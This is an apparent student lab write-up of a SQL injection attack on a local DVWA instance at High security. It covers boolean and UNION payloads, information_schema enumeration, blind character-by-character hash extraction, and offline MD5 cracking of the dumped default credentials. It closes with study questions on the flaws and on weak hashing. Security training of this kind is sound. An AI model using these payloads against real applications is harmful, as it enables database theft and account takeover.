# Part C: DVWA SQL Injection (High security)

All of this was done on my own local DVWA (Docker image `vulnerables/web-dvwa`, DVWA v1.10) at `http://localhost`, logged in as `admin`, with DVWA Security set to **High**. Nothing was tried on any other system.

Screenshots are in the `screenshots/` folder. The cracking script is `crack_md5.py`.

## Stage 1: Access mapping

At High, the SQL Injection page has no input box. It only has a link "Click here to change your ID". The link opens a small popup page (`session-input.php`) with a text box. When the form is submitted, the ID is sent by POST and saved in the PHP session. The main page then reads the ID from `$_SESSION['id']` and puts it in this query (View Source, `high.php`):

```php
$id = $_SESSION[ 'id' ];
$query  = "SELECT first_name, last_name FROM users WHERE user_id = '$id' LIMIT 1;";
$result = mysqli_query($GLOBALS["___mysqli_ston"], $query ) or die( '<pre>Something went wrong.</pre>' );
```

So the input reaches the query through the session, not through the request of the page that shows the result. The ID is still put inside quotes without any escaping, so it is still injectable. If the query fails, the page only shows "Something went wrong." and not the database error.

How it is different from the other levels:

| Level | How the ID is sent | Query | Errors |
|---|---|---|---|
| Low | GET parameter in the URL from a text box | `user_id = '$id'` | Full MySQL error is shown |
| Medium | POST from a dropdown | `user_id = $id` (no quotes) with `mysqli_real_escape_string()` | MySQL error is shown |
| High | POST from a separate popup page, stored in the session | `user_id = '$id' LIMIT 1` | Only "Something went wrong." |

Screenshots: `C1-sqli-page-high.png`, `C1-session-input-popup.png`, `C1-view-source-high.png`

## All queries in order

Every query below was typed in the popup and then the main SQL Injection page was opened to see the result.

| # | Stage | Query | What it revealed |
|---|---|---|---|
| 1 | 2 | `1` | Normal input shows one row (admin admin), the baseline |
| 2 | 2 | `1'` | Page only shows "Something went wrong.", so the quote breaks the query |
| 3 | 2 | `1' AND 1=1#` | Always true: the admin row is shown |
| 4 | 2 | `1' AND 1=2#` | Always false: nothing is shown, so my condition is run by the database |
| 5 | 2 | `1' AND 1=1-- ` (space after the dashes) | Works the same as `#` |
| 6 | 2 | `1' AND 1=1--` (no space) | "Something went wrong.", the `--` comment needs a space |
| 7 | 3 | `1' ORDER BY 10#` | Error, so fewer than 10 columns |
| 8 | 3 | `1' ORDER BY 5#` | Error, so fewer than 5 columns |
| 9 | 3 | `1' ORDER BY 3#` | Error, so fewer than 3 columns |
| 10 | 3 | `1' ORDER BY 2#` | Works, so the query returns exactly 2 columns |
| 11 | 3 | `1' UNION SELECT 'col1','col2'#` | Union with 2 columns works and shows col1 and col2 in the output |
| 12 | 4 | `1' UNION SELECT @@version_comment, @@version#` | DBMS is MariaDB, version 10.1.26-MariaDB-0+deb9u1 (Debian 9.1) |
| 13 | 4 | `1' UNION SELECT database(), user()#` | Current database is `dvwa`, database user is `app@localhost` |
| 14 | 5 | `1' UNION SELECT table_name, table_type FROM information_schema.tables WHERE table_schema=database()#` | Tables in dvwa: `guestbook` and `users` |
| 15 | 5 | `1' UNION SELECT column_name, data_type FROM information_schema.columns WHERE table_schema=database() AND table_name='users'#` | Columns of users: user_id, first_name, last_name, user, password, avatar, last_login, failed_login |
| 16-21 | 6 | Length of the admin hash (see Stage 6) | Length is 32 |
| 22-29 | 6 | First character of the admin hash (see Stage 6) | First character is `5` |
| 30 | 7 | `1' UNION SELECT user, password FROM users#` | Every username and password hash (see Stage 7) |

## Stage 2: Confirm injectability

The quote probe (`1'`) gives "Something went wrong." This shows the quote breaks the SQL, but it does not show any database error. To confirm it without relying on errors, I used a boolean test. `1' AND 1=1#` shows the admin row and `1' AND 1=2#` shows nothing. The only difference is the condition, so the database is running my input.

Screenshots: `C2-quote-probe.png`, `C2-boolean-true.png`, `C2-boolean-false.png`

## Stage 3: Column count

Instead of trying UNION with 1, 2, 3 columns one by one, I used `ORDER BY` and halved the range each time. `ORDER BY n` only works if there are at least n columns. 10 failed, 5 failed, 3 failed and 2 worked, so there are 2 columns. Then `UNION SELECT 'col1','col2'` confirmed it.

Screenshots: `C3-order-by-3.png`, `C3-order-by-2.png`, `C3-union-two-columns.png`

## Stage 4: Back end

| Item | Value |
|---|---|
| DBMS | MariaDB (MySQL compatible) |
| Version | 10.1.26-MariaDB-0+deb9u1 |
| Current database | dvwa |
| Database user | app@localhost |

Screenshots: `C4-dbms-version.png`, `C4-database-name.png`

## Stage 5: Schema

From `information_schema.tables` the dvwa database has two tables: `guestbook` and `users`. From `information_schema.columns` the `users` table has: user_id (int), first_name (varchar), last_name (varchar), user (varchar), password (varchar), avatar (varchar), last_login (timestamp), failed_login (int).

Screenshots: `C5-tables.png`, `C5-users-columns.png`

## Stage 6: Blind boolean extraction

Here the page only tells me true or false. If the condition is true the normal admin row is shown, and if it is false nothing is shown. The extracted value itself never appears on the page.

Length of the admin password hash:

| Query | Result |
|---|---|
| `1' AND LENGTH((SELECT password FROM users WHERE user='admin'))>16#` | True |
| `1' AND LENGTH((SELECT password FROM users WHERE user='admin'))>24#` | True |
| `1' AND LENGTH((SELECT password FROM users WHERE user='admin'))>28#` | True |
| `1' AND LENGTH((SELECT password FROM users WHERE user='admin'))>30#` | True |
| `1' AND LENGTH((SELECT password FROM users WHERE user='admin'))>31#` | True |
| `1' AND LENGTH((SELECT password FROM users WHERE user='admin'))=32#` | True |

So the hash is 32 characters long, which is the length of an MD5 hash in hex.

First character of the admin hash, by comparing its ASCII code:

| Query | Result |
|---|---|
| `1' AND ASCII(SUBSTRING((SELECT password FROM users WHERE user='admin'),1,1))>96#` | False |
| `1' AND ASCII(SUBSTRING((SELECT password FROM users WHERE user='admin'),1,1))>64#` | False |
| `1' AND ASCII(SUBSTRING((SELECT password FROM users WHERE user='admin'),1,1))>48#` | True |
| `1' AND ASCII(SUBSTRING((SELECT password FROM users WHERE user='admin'),1,1))>56#` | False |
| `1' AND ASCII(SUBSTRING((SELECT password FROM users WHERE user='admin'),1,1))>52#` | True |
| `1' AND ASCII(SUBSTRING((SELECT password FROM users WHERE user='admin'),1,1))>54#` | False |
| `1' AND ASCII(SUBSTRING((SELECT password FROM users WHERE user='admin'),1,1))>53#` | False |
| `1' AND ASCII(SUBSTRING((SELECT password FROM users WHERE user='admin'),1,1))=53#` | True |

ASCII 53 is `5`, so the first character of the admin hash is `5`. This matches the hash from Stage 7 (`5f4dcc3b...`).

Screenshots: `C6-length-equals-32.png`, `C6-char-false.png` (false, nothing shown), `C6-char-true.png` (true, admin row shown)

## Stage 7: Full extraction

Query: `1' UNION SELECT user, password FROM users#`

| Username | Password hash |
|---|---|
| admin | 5f4dcc3b5aa765d61d8327deb882cf99 |
| gordonb | e99a18c428cb38d5f260853678922e03 |
| 1337 | 8d3533d75ae2c3966d7e0d4fcc69216b |
| pablo | 0d107d09f5bbe40cade3de5c71e9e9b7 |
| smithy | 5f4dcc3b5aa765d61d8327deb882cf99 |

(The first row in the screenshot, admin admin, is the normal result of `user_id = '1'`.)

Screenshot: `C7-users-dump.png`

## Stage 8: Offline cracking

The hashes are 32 hex characters and have no salt, so they are MD5. I cracked them offline with a small dictionary attack in Python (`crack_md5.py`). It takes the MD5 of each word in a list of common passwords and compares it with the dumped hashes.

| Username | Hash | Password |
|---|---|---|
| admin | 5f4dcc3b5aa765d61d8327deb882cf99 | password |
| gordonb | e99a18c428cb38d5f260853678922e03 | abc123 |
| 1337 | 8d3533d75ae2c3966d7e0d4fcc69216b | charley |
| pablo | 0d107d09f5bbe40cade3de5c71e9e9b7 | letmein |
| smithy | 5f4dcc3b5aa765d61d8327deb882cf99 | password |

All five cracked straight away because they are common words. None of them failed. admin and smithy have the same hash, which already shows they use the same password.

Screenshot: `C8-offline-cracking.png`

## Questions

**1. Why does High security change where your input is sent, and why does that matter for how you attack it?**
At High the ID is entered on a separate page and stored in the session, and the result is shown on another page. This stops simple automated tools that send a payload and read the answer from the same response. For the attack it means every payload has to be submitted in the popup first and then the main page has to be loaded to see the result. It does not fix the problem, because the session value is still put straight into the query.

**2. What is the difference between the comment styles `--` and `#` in SQL? Which one worked here, and why?**
Both start a comment in MySQL and MariaDB. `#` comments out the rest of the line on its own. `--` only works when it is followed by a space, otherwise it is not treated as a comment. Here `#` worked, and `-- ` worked only with the space after it (`1' AND 1=1--` without the space gave "Something went wrong."). I used `#` because it is easier to type and it also removes the closing quote and the `LIMIT 1` from the query.

**3. What does information_schema give you access to, and why is it useful during injection?**
information_schema is a built in database that stores the details of all databases, tables and columns, including their names and data types. During injection it lets me list the tables and columns of the target database, so I do not have to guess names like `users` or `password`.

**4. Why is UNION-based injection only possible once you know the exact column count?**
In a UNION both SELECT statements must return the same number of columns. If the numbers do not match, the database gives an error and no data is returned (here only "Something went wrong."). So I first had to find that the original query returns 2 columns.

**5. Why did you need a blind technique at all in Stage 6, if UNION-based extraction was eventually possible in Stage 7?**
The blind technique works even when the page does not print any data or errors, for example when the output is hidden or only a "found" or "not found" message is shown (like the SQL Injection (Blind) page). It also confirms the injection without depending on what the page prints. In a real application UNION output is often not shown, so boolean extraction is the method that still works.

**6. What hashing algorithm does DVWA use for passwords, and what makes it weak?**
DVWA stores passwords as MD5 hashes. MD5 is very fast, so an attacker can try billions of guesses quickly. There is no salt, so the same password always gives the same hash (admin and smithy) and precomputed lookup tables like CrackStation can crack common passwords instantly. MD5 is also broken for collisions, so it should not be used for passwords. A slow, salted algorithm like bcrypt should be used instead.
